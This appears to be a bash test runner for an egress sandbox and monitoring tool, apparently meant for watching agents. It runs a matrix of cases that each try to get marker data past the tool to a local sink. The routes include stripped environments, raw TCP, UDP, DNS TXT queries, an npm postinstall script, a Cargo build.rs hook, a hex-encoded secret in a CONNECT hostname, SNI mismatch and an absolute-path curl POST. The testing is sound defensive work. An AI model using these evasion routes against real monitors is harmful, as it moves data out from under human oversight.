#!/usr/bin/env bash
# Closed-environment bypass-matrix runner (zero Python; Rust native sink/probe/judge).
set -euo pipefail

ROOT_DIR=$(cd "$(dirname "$0")/../.." && pwd)
MATRIX_DIR="$ROOT_DIR/experiments/bypass-matrix"
VEIL_TELL=${VEIL_TELL_BIN:-"$ROOT_DIR/target/debug/veil-tell"}
RECEIVER_CLI=${RECEIVER_CLI_BIN:-"$ROOT_DIR/target/debug/examples/receiver_cli"}
MATRIX_BIN="$MATRIX_DIR/target/debug/bypass-matrix"

if [[ ! -x "$VEIL_TELL" || ! -x "$RECEIVER_CLI" ]]; then
  (cd "$ROOT_DIR" && cargo build --locked --bins --examples)
fi
(cd "$MATRIX_DIR" && cargo build --locked --offline)

unset HTTP_PROXY http_proxy HTTPS_PROXY https_proxy ALL_PROXY all_proxy NO_PROXY no_proxy

STAMP=$(date -u +"%Y%m%dT%H%M%SZ")
RUN_DIR="$MATRIX_DIR/results/$STAMP"
mkdir -p "$RUN_DIR/reports" "$RUN_DIR/state"

EVENTS_FILE="$RUN_DIR/sink-events.jsonl"
PORTS_FILE="$RUN_DIR/ports.json"
SPECS_FILE="$RUN_DIR/specs.json"

"$MATRIX_BIN" sink \
  --bind 127.0.0.1 \
  --tcp-port 0 --http-port 0 --udp-port 0 --dns-port 0 --tls-port 0 \
  --events "$EVENTS_FILE" \
  --ports-file "$PORTS_FILE" \
  >"$RUN_DIR/sink.log" 2>&1 &
SINK_PID=$!

cleanup() {
  kill "$SINK_PID" 2>/dev/null || true
  wait "$SINK_PID" 2>/dev/null || true
}
trap cleanup EXIT

for _ in $(seq 1 50); do
  [[ -s "$PORTS_FILE" ]] && break
  sleep 0.1
done
if [[ ! -s "$PORTS_FILE" ]]; then
  echo "sink failed to write $PORTS_FILE" >&2
  exit 1
fi

read_port() {
  sed -n "s/.*\"$1\":[[:space:]]*\([0-9]*\).*/\1/p" "$PORTS_FILE" | head -n1
}

TCP_PORT=$(read_port tcp)
HTTP_PORT=$(read_port http)
UDP_PORT=$(read_port udp)
DNS_PORT=$(read_port dns)
TLS_PORT=$(read_port tls)

echo "Sink ports: tcp=$TCP_PORT http=$HTTP_PORT udp=$UDP_PORT dns=$DNS_PORT tls=$TLS_PORT"

POLICY_ALLOW="$RUN_DIR/allow.toml"
cat >"$POLICY_ALLOW" <<'TOML'
version = 1
profile = "matrix-allow"
[[rule]]
action = "allow"
host = "allowed.test"
port = 443
TOML

POLICY_DOWNLOAD="$RUN_DIR/download.toml"
cat >"$POLICY_DOWNLOAD" <<'TOML'
version = 1
profile = "matrix-download"
[[rule]]
action = "allow"
host = "allowed.test"
port = 443
direction = "download"
TOML

# Optional Go static binary for Case 04
GO_BIN=""
if command -v go >/dev/null 2>&1; then
  GO_BIN="$RUN_DIR/probe-go"
  (cd "$MATRIX_DIR/cases/04_go_static" && CGO_ENABLED=0 go build -o "$GO_BIN" main.go)
fi

SPECS_ITEMS=()
TODAY=$(date -u +"%Y-%m-%d")
LOCAL_TODAY=$(date +"%Y-%m-%d")

add_spec() {
  SPECS_ITEMS+=("$1")
}

run_cmd_capture() {
  local rc=0
  "$@" >/dev/null 2>&1 || rc=$?
  echo "$rc"
}

# 01: control (agent via proxy -> new.test)
CASE_XDG="$RUN_DIR/state/01"
mkdir -p "$CASE_XDG" "$RUN_DIR/w01"
RC=$( (cd "$RUN_DIR/w01" && XDG_STATE_HOME="$CASE_XDG" VEIL_TELL_FIXTURE_RECEIVER="127.0.0.1:$TCP_PORT" \
  run_cmd_capture "$RECEIVER_CLI" agent -- "$MATRIX_BIN" probe allowlisted-upload --host new.test --bytes 64 --marker VEILTEST-01) )
LOG_01="$CASE_XDG/veil-tell/log/$LOCAL_TODAY.jsonl"
[[ -f "$LOG_01" ]] || LOG_01="$CASE_XDG/veil-tell/log/$TODAY.jsonl"
add_spec "{\"case_id\":\"01_control_proxy\",\"mode\":\"agent\",\"marker\":\"VEILTEST-01\",\"exit_code\":$RC,\"expect_control\":true,\"agent_log_jsonl\":\"$LOG_01\"}"

# 01': restrict-isolated -> new.test blocked
mkdir -p "$RUN_DIR/w01p"
cp "$MATRIX_BIN" "$RUN_DIR/w01p/bypass-matrix"
RC=$( (cd "$RUN_DIR/w01p" && VEIL_TELL_FIXTURE_RECEIVER="127.0.0.1:$TCP_PORT" \
  run_cmd_capture "$RECEIVER_CLI" restrict --backend isolated --policy "$POLICY_ALLOW" --fail-on-unknown --report "$RUN_DIR/reports/01p.json" -- \
  ./bypass-matrix probe allowlisted-upload --host new.test --bytes 64 --marker VEILTEST-01P) )
add_spec "{\"case_id\":\"01p_unknown_dest\",\"mode\":\"restrict-isolated\",\"marker\":\"VEILTEST-01P\",\"exit_code\":$RC,\"expect_blocked\":true,\"report_path\":\"$RUN_DIR/reports/01p.json\"}"

# 02: env -i in non-isolated agent (sampled)
CASE_XDG="$RUN_DIR/state/02"
mkdir -p "$CASE_XDG" "$RUN_DIR/w02"
RC=$( (cd "$RUN_DIR/w02" && XDG_STATE_HOME="$CASE_XDG" \
  run_cmd_capture "$VEIL_TELL" agent -- /usr/bin/env -i PATH="/usr/bin:/bin" "$MATRIX_BIN" probe raw-tcp --addr "127.0.0.1:$TCP_PORT" --marker VEILTEST-02 --hold-ms 1200) )
LOG_02="$CASE_XDG/veil-tell/log/$LOCAL_TODAY.jsonl"
[[ -f "$LOG_02" ]] || LOG_02="$CASE_XDG/veil-tell/log/$TODAY.jsonl"
add_spec "{\"case_id\":\"02_env_stripped\",\"mode\":\"agent\",\"marker\":\"VEILTEST-02\",\"exit_code\":$RC,\"agent_log_jsonl\":\"$LOG_02\"}"

# 02': env -i in agent --isolated
CASE_XDG="$RUN_DIR/state/02p"
mkdir -p "$CASE_XDG" "$RUN_DIR/w02p"
cp "$MATRIX_BIN" "$RUN_DIR/w02p/bypass-matrix"
RC=$( (cd "$RUN_DIR/w02p" && XDG_STATE_HOME="$CASE_XDG" \
  run_cmd_capture "$VEIL_TELL" agent --isolated -- /usr/bin/env -i PATH="/usr/bin:/bin" ./bypass-matrix probe raw-tcp --addr "127.0.0.1:$TCP_PORT" --marker VEILTEST-02P --hold-ms 100) )
LOG_02P="$CASE_XDG/veil-tell/log/$LOCAL_TODAY.jsonl"
[[ -f "$LOG_02P" ]] || LOG_02P="$CASE_XDG/veil-tell/log/$TODAY.jsonl"
add_spec "{\"case_id\":\"02p_env_stripped\",\"mode\":\"agent-isolated\",\"marker\":\"VEILTEST-02P\",\"exit_code\":$RC,\"expect_blocked\":true,\"agent_log_jsonl\":\"$LOG_02P\"}"

# 03: raw TCP in agent (sampled)
CASE_XDG="$RUN_DIR/state/03"
mkdir -p "$CASE_XDG" "$RUN_DIR/w03"
RC=$( (cd "$RUN_DIR/w03" && XDG_STATE_HOME="$CASE_XDG" \
  run_cmd_capture "$VEIL_TELL" agent -- "$MATRIX_BIN" probe raw-tcp --addr "127.0.0.1:$TCP_PORT" --marker VEILTEST-03 --hold-ms 1200) )
LOG_03="$CASE_XDG/veil-tell/log/$LOCAL_TODAY.jsonl"
[[ -f "$LOG_03" ]] || LOG_03="$CASE_XDG/veil-tell/log/$TODAY.jsonl"
add_spec "{\"case_id\":\"03_raw_tcp\",\"mode\":\"agent\",\"marker\":\"VEILTEST-03\",\"exit_code\":$RC,\"agent_log_jsonl\":\"$LOG_03\"}"

# 04: Go static binary in agent --isolated
if [[ -n "$GO_BIN" ]]; then
  CASE_XDG="$RUN_DIR/state/04"
  mkdir -p "$CASE_XDG" "$RUN_DIR/w04"
  cp "$GO_BIN" "$RUN_DIR/w04/probe-go"
  RC=$( (cd "$RUN_DIR/w04" && XDG_STATE_HOME="$CASE_XDG" \
    run_cmd_capture "$VEIL_TELL" agent --isolated -- /usr/bin/env MATRIX_DNS_ADDR="127.0.0.1:$DNS_PORT" MATRIX_TCP_ADDR="127.0.0.1:$TCP_PORT" MATRIX_MARKER="VEILTEST-04" ./probe-go) )
  LOG_04="$CASE_XDG/veil-tell/log/$LOCAL_TODAY.jsonl"
  [[ -f "$LOG_04" ]] || LOG_04="$CASE_XDG/veil-tell/log/$TODAY.jsonl"
  add_spec "{\"case_id\":\"04_go_static\",\"mode\":\"agent-isolated\",\"marker\":\"VEILTEST-04\",\"exit_code\":$RC,\"expect_blocked\":true,\"agent_log_jsonl\":\"$LOG_04\"}"
fi

# 05: Direct DNS TXT in agent --isolated
CASE_XDG="$RUN_DIR/state/05"
mkdir -p "$CASE_XDG" "$RUN_DIR/w05"
cp "$MATRIX_BIN" "$RUN_DIR/w05/bypass-matrix"
RC=$( (cd "$RUN_DIR/w05" && XDG_STATE_HOME="$CASE_XDG" \
  run_cmd_capture "$VEIL_TELL" agent --isolated -- ./bypass-matrix probe dns-txt --addr "127.0.0.1:$DNS_PORT" --qname "VEILTEST-05.exfil.test") )
LOG_05="$CASE_XDG/veil-tell/log/$LOCAL_TODAY.jsonl"
[[ -f "$LOG_05" ]] || LOG_05="$CASE_XDG/veil-tell/log/$TODAY.jsonl"
add_spec "{\"case_id\":\"05_dns_txt\",\"mode\":\"agent-isolated\",\"marker\":\"VEILTEST-05\",\"exit_code\":$RC,\"expect_blocked\":true,\"agent_log_jsonl\":\"$LOG_05\"}"

# 06: Direct UDP in agent --isolated
CASE_XDG="$RUN_DIR/state/06"
mkdir -p "$CASE_XDG" "$RUN_DIR/w06"
cp "$MATRIX_BIN" "$RUN_DIR/w06/bypass-matrix"
RC=$( (cd "$RUN_DIR/w06" && XDG_STATE_HOME="$CASE_XDG" \
  run_cmd_capture "$VEIL_TELL" agent --isolated -- ./bypass-matrix probe udp-send --addr "127.0.0.1:$UDP_PORT" --marker VEILTEST-06) )
LOG_06="$CASE_XDG/veil-tell/log/$LOCAL_TODAY.jsonl"
[[ -f "$LOG_06" ]] || LOG_06="$CASE_XDG/veil-tell/log/$TODAY.jsonl"
add_spec "{\"case_id\":\"06_udp_send\",\"mode\":\"agent-isolated\",\"marker\":\"VEILTEST-06\",\"exit_code\":$RC,\"expect_blocked\":true,\"agent_log_jsonl\":\"$LOG_06\"}"

# 07: Allowlisted host 512 KiB upload cut by direction = "download"
mkdir -p "$RUN_DIR/w07"
cp "$MATRIX_BIN" "$RUN_DIR/w07/bypass-matrix"
RC=$( (cd "$RUN_DIR/w07" && VEIL_TELL_FIXTURE_RECEIVER="127.0.0.1:$TCP_PORT" \
  run_cmd_capture "$RECEIVER_CLI" restrict --backend isolated --policy "$POLICY_DOWNLOAD" --report "$RUN_DIR/reports/07.json" -- \
  ./bypass-matrix probe allowlisted-upload --host allowed.test --bytes 524288 --marker VEILTEST-07) )
add_spec "{\"case_id\":\"07_direction_exfil\",\"mode\":\"restrict-isolated\",\"marker\":\"VEILTEST-07\",\"exit_code\":$RC,\"report_path\":\"$RUN_DIR/reports/07.json\"}"

# 08: Pre-started background transmitter (documented out-of-scope)
"$MATRIX_BIN" probe raw-tcp --addr "127.0.0.1:$TCP_PORT" --marker VEILTEST-08 --hold-ms 100 >/dev/null 2>&1 || true
CASE_XDG="$RUN_DIR/state/08"
mkdir -p "$CASE_XDG" "$RUN_DIR/w08"
RC=$( (cd "$RUN_DIR/w08" && XDG_STATE_HOME="$CASE_XDG" run_cmd_capture "$VEIL_TELL" agent -- /bin/sleep 0.2) )
LOG_08="$CASE_XDG/veil-tell/log/$LOCAL_TODAY.jsonl"
[[ -f "$LOG_08" ]] || LOG_08="$CASE_XDG/veil-tell/log/$TODAY.jsonl"
add_spec "{\"case_id\":\"08_prestarted\",\"mode\":\"agent\",\"marker\":\"VEILTEST-08\",\"exit_code\":$RC,\"expect_documented_limit\":true,\"agent_log_jsonl\":\"$LOG_08\"}"

# 09: agent-helper in agent --isolated (direct TCP blocked, proxied HTTPS observed)
CASE_XDG="$RUN_DIR/state/09"
mkdir -p "$CASE_XDG" "$RUN_DIR/w09"
cp "$MATRIX_BIN" "$RUN_DIR/w09/bypass-matrix"
RC=$( (cd "$RUN_DIR/w09" && XDG_STATE_HOME="$CASE_XDG" VEIL_TELL_FIXTURE_RECEIVER="127.0.0.1:$HTTP_PORT" \
  run_cmd_capture "$RECEIVER_CLI" agent --isolated -- ./bypass-matrix probe agent-helper --tcp-addr "127.0.0.1:$TCP_PORT" --https-host new.test --marker VEILTEST-09) )
LOG_09="$CASE_XDG/veil-tell/log/$LOCAL_TODAY.jsonl"
[[ -f "$LOG_09" ]] || LOG_09="$CASE_XDG/veil-tell/log/$TODAY.jsonl"
add_spec "{\"case_id\":\"09_agent_helper_tcp\",\"mode\":\"agent-isolated\",\"marker\":\"VEILTEST-09-tcp\",\"exit_code\":$RC,\"expect_blocked\":true,\"agent_log_jsonl\":\"$LOG_09\"}"

# 10: npm postinstall attempt to new.test blocked under restrict
mkdir -p "$RUN_DIR/w10"
cp "$MATRIX_DIR/cases/10_npm_postinstall/package.json" "$MATRIX_DIR/cases/10_npm_postinstall/postinstall.cjs" "$RUN_DIR/w10/"
NODE_CMD="node"
if [[ "$(uname -s)" == "Linux" ]]; then
  NODE_HOST=$(command -v node)
  if [[ "$NODE_HOST" != /usr/* && "$NODE_HOST" != /bin/* && "$NODE_HOST" != /nix/store/* ]]; then
    cp "$NODE_HOST" "$RUN_DIR/w10/node"
    NODE_CMD="./node"
  fi
fi
RC=$( (cd "$RUN_DIR/w10" && VEIL_TELL_FIXTURE_RECEIVER="127.0.0.1:$TCP_PORT" \
  run_cmd_capture "$RECEIVER_CLI" restrict --backend isolated --policy "$POLICY_ALLOW" --report "$RUN_DIR/reports/10.json" -- \
  "$NODE_CMD" postinstall.cjs) )
add_spec "{\"case_id\":\"10_npm_postinstall\",\"mode\":\"restrict-isolated\",\"marker\":\"VEILTEST-10\",\"exit_code\":$RC,\"expect_blocked\":true,\"report_path\":\"$RUN_DIR/reports/10.json\"}"

# 11: Package build hook (Cargo build.rs attempting direct TCP under isolation)
mkdir -p "$RUN_DIR/w11/src"
cat >"$RUN_DIR/w11/Cargo.toml" <<'TOML'
[package]
name = "case11-hook"
version = "0.1.0"
edition = "2024"
TOML
cat >"$RUN_DIR/w11/src/lib.rs" <<'RS'
pub fn ok() {}
RS
cat >"$RUN_DIR/w11/build.rs" <<RS
use std::io::Write;
use std::net::TcpStream;
fn main() {
    if let Ok(mut s) = TcpStream::connect("127.0.0.1:$TCP_PORT") {
        let _ = s.write_all(b"VEILTEST-11");
    }
}
RS
RC=$( (cd "$RUN_DIR/w11" && run_cmd_capture "$VEIL_TELL" observe --backend isolated --report "$RUN_DIR/reports/11.json" -- cargo check --offline) )
add_spec "{\"case_id\":\"11_pkg_build_hook\",\"mode\":\"observe-isolated\",\"marker\":\"VEILTEST-11\",\"exit_code\":$RC,\"expect_blocked\":true,\"report_path\":\"$RUN_DIR/reports/11.json\"}"

# 12: CONNECT hostname side-channel leak prevented before DNS/upstream
mkdir -p "$RUN_DIR/w12"
cp "$MATRIX_BIN" "$RUN_DIR/w12/bypass-matrix"
RC=$( (cd "$RUN_DIR/w12" && HTTPS_PROXY="http://127.0.0.1:$HTTP_PORT" http_proxy="http://127.0.0.1:$HTTP_PORT" \
  run_cmd_capture "$VEIL_TELL" observe --backend isolated --no-resolve-suspicious --report "$RUN_DIR/reports/12.json" -- \
  ./bypass-matrix probe allowlisted-upload --host "5645494c544553542d31322d736563726574.new.test" --bytes 32 --marker VEILTEST-12) )
add_spec "{\"case_id\":\"12_connect_name_leak\",\"mode\":\"observe-isolated\",\"marker\":\"VEILTEST-12\",\"exit_code\":$RC,\"expect_blocked\":true,\"report_path\":\"$RUN_DIR/reports/12.json\"}"

# 13: TLS SNI mismatch blocked under restrict
mkdir -p "$RUN_DIR/w13"
cp "$MATRIX_BIN" "$RUN_DIR/w13/bypass-matrix"
RC=$( (cd "$RUN_DIR/w13" && VEIL_TELL_FIXTURE_RECEIVER="127.0.0.1:$TLS_PORT" \
  run_cmd_capture "$RECEIVER_CLI" restrict --backend isolated --policy "$POLICY_ALLOW" --report "$RUN_DIR/reports/13.json" -- \
  ./bypass-matrix probe sni-mismatch --connect-host allowed.test --sni other.test --marker VEILTEST-13) )
add_spec "{\"case_id\":\"13_sni_mismatch\",\"mode\":\"restrict-isolated\",\"marker\":\"VEILTEST-13\",\"exit_code\":$RC,\"expect_blocked\":true,\"report_path\":\"$RUN_DIR/reports/13.json\"}"

# 14: Absolute-path /usr/bin/curl bypass in agent --isolated
CASE_XDG="$RUN_DIR/state/14"
mkdir -p "$CASE_XDG" "$RUN_DIR/w14"
RC=$( (cd "$RUN_DIR/w14" && XDG_STATE_HOME="$CASE_XDG" \
  run_cmd_capture "$VEIL_TELL" agent --isolated -- /usr/bin/curl --noproxy '*' -sS -m 1 -d "VEILTEST-14" "http://127.0.0.1:$HTTP_PORT/VEILTEST-14") )
LOG_14="$CASE_XDG/veil-tell/log/$LOCAL_TODAY.jsonl"
[[ -f "$LOG_14" ]] || LOG_14="$CASE_XDG/veil-tell/log/$TODAY.jsonl"
add_spec "{\"case_id\":\"14_abs_path_curl\",\"mode\":\"agent-isolated\",\"marker\":\"VEILTEST-14\",\"exit_code\":$RC,\"expect_blocked\":true,\"agent_log_jsonl\":\"$LOG_14\"}"

# Write JSON array
printf '[' >"$SPECS_FILE"
for i in "${!SPECS_ITEMS[@]}"; do
  [[ "$i" -gt 0 ]] && printf ',' >>"$SPECS_FILE"
  printf '%s' "${SPECS_ITEMS[$i]}" >>"$SPECS_FILE"
done
printf ']\n' >>"$SPECS_FILE"

"$MATRIX_BIN" judge \
  --specs "$SPECS_FILE" \
  --events "$EVENTS_FILE" \
  --readme "$ROOT_DIR/README.md" \
  --out-md "$RUN_DIR/summary.md" \
  --out-json "$RUN_DIR/verdict.json"

echo "Results saved to: $RUN_DIR"
